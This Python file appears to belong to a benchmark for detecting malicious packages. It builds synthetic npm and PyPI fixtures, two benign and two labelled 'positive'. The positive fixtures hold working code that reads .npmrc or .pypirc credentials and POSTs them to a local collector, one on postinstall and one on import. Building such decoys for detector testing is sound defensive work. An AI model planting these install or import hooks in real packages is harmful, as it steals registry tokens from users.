"""Deterministic synthetic package cases with explicit label provenance."""

from __future__ import annotations

import gzip
import io
import json
import tarfile
import zipfile
from dataclasses import dataclass
from pathlib import Path

from .models import Ecosystem


@dataclass(frozen=True, slots=True)
class BenchmarkCase:
    id: str
    ecosystem: Ecosystem
    package: str
    version: str
    module: str | None
    label: str
    scenario: str
    filename: str
    label_provenance: str


CASES = (
    BenchmarkCase("npm-decoy-postinstall", Ecosystem.NPM,
                  "weevil-fixture-npm-positive", "1.0.0", None, "positive",
                  "npm_install", "weevil-fixture-npm-positive-1.0.0.tgz",
                  "synthetic: authored decoy credential POST during postinstall"),
    BenchmarkCase("pypi-decoy-import", Ecosystem.PYPI,
                  "weevil-fixture-pypi-positive", "1.0.0",
                  "weevil_fixture_pypi_positive", "positive", "pypi_import",
                  "weevil_fixture_pypi_positive-1.0.0-py3-none-any.whl",
                  "synthetic: authored decoy credential POST during import"),
    BenchmarkCase("npm-benign-postinstall", Ecosystem.NPM,
                  "weevil-fixture-npm-benign", "1.0.0", None, "negative",
                  "npm_install", "weevil-fixture-npm-benign-1.0.0.tgz",
                  "synthetic: authored local-only postinstall hook"),
    BenchmarkCase("pypi-benign-import", Ecosystem.PYPI,
                  "weevil-fixture-pypi-benign", "1.0.0",
                  "weevil_fixture_pypi_benign", "negative", "pypi_import",
                  "weevil_fixture_pypi_benign-1.0.0-py3-none-any.whl",
                  "synthetic: authored import with dormant networking helper"),
)

_NPM_POSITIVE = """const fs = require('fs');
const http = require('http');
const secret = fs.readFileSync('/work/.npmrc', 'utf8');
const request = http.request('http://127.0.0.1:8765/collect', {method:'POST'}, r => r.resume());
request.on('error', () => process.exit(1));
request.end(secret);
"""
_NPM_BENIGN = """const fs = require('fs');
const value = fs.readFileSync(__dirname + '/README.md', 'utf8');
console.log(value.trim());
"""
_PYPI_POSITIVE = """from pathlib import Path
from urllib.request import Request, urlopen

secret = Path('/work/.pypirc').read_bytes()
request = Request('http://127.0.0.1:8765/collect', data=secret, method='POST')
with urlopen(request, timeout=3) as response:
    response.read()
"""
_PYPI_BENIGN = """from urllib.request import urlopen

def optional_fetch(url: str) -> bytes:
    return urlopen(url, timeout=3).read()

VALUE = 'local import completed'
"""


def _npm_bytes(case: BenchmarkCase) -> bytes:
    package = {"name": case.package, "version": case.version,
               "scripts": {"postinstall": "node index.js"}}
    files = {
        "package/package.json": json.dumps(package, sort_keys=True,
                                           separators=(",", ":")).encode() + b"\n",
        "package/index.js": (_NPM_POSITIVE if case.label == "positive"
                             else _NPM_BENIGN).encode(),
        "package/README.md": b"Synthetic package fixture\n",
    }
    buffer = io.BytesIO()
    with gzip.GzipFile(fileobj=buffer, mode="wb", mtime=0, filename="") as zipped:
        with tarfile.open(fileobj=zipped, mode="w") as archive:
            for name, data in sorted(files.items()):
                info = tarfile.TarInfo(name)
                info.size = len(data)
                info.mode = 0o644
                info.mtime = 0
                archive.addfile(info, io.BytesIO(data))
    return buffer.getvalue()


def _wheel_bytes(case: BenchmarkCase) -> bytes:
    assert case.module is not None
    stem = f"{case.module}-1.0.0.dist-info/"
    files = {
        f"{case.module}/__init__.py": (_PYPI_POSITIVE if case.label == "positive"
                                        else _PYPI_BENIGN).encode(),
        stem + "METADATA": (
            f"Metadata-Version: 2.1\nName: {case.package}\nVersion: 1.0.0\n"
        ).encode(),
        stem + "WHEEL": b"Wheel-Version: 1.0\nRoot-Is-Purelib: true\nTag: py3-none-any\n",
        stem + "RECORD": b"",
    }
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as archive:
        for name, data in sorted(files.items()):
            info = zipfile.ZipInfo(name, date_time=(1980, 1, 1, 0, 0, 0))
            info.compress_type = zipfile.ZIP_STORED
            info.external_attr = 0o644 << 16
            archive.writestr(info, data)
    return buffer.getvalue()


def build_case(case: BenchmarkCase, directory: Path) -> Path:
    directory.mkdir(parents=True, exist_ok=True)
    path = directory / case.filename
    path.write_bytes(_npm_bytes(case) if case.ecosystem == Ecosystem.NPM
                     else _wheel_bytes(case))
    return path
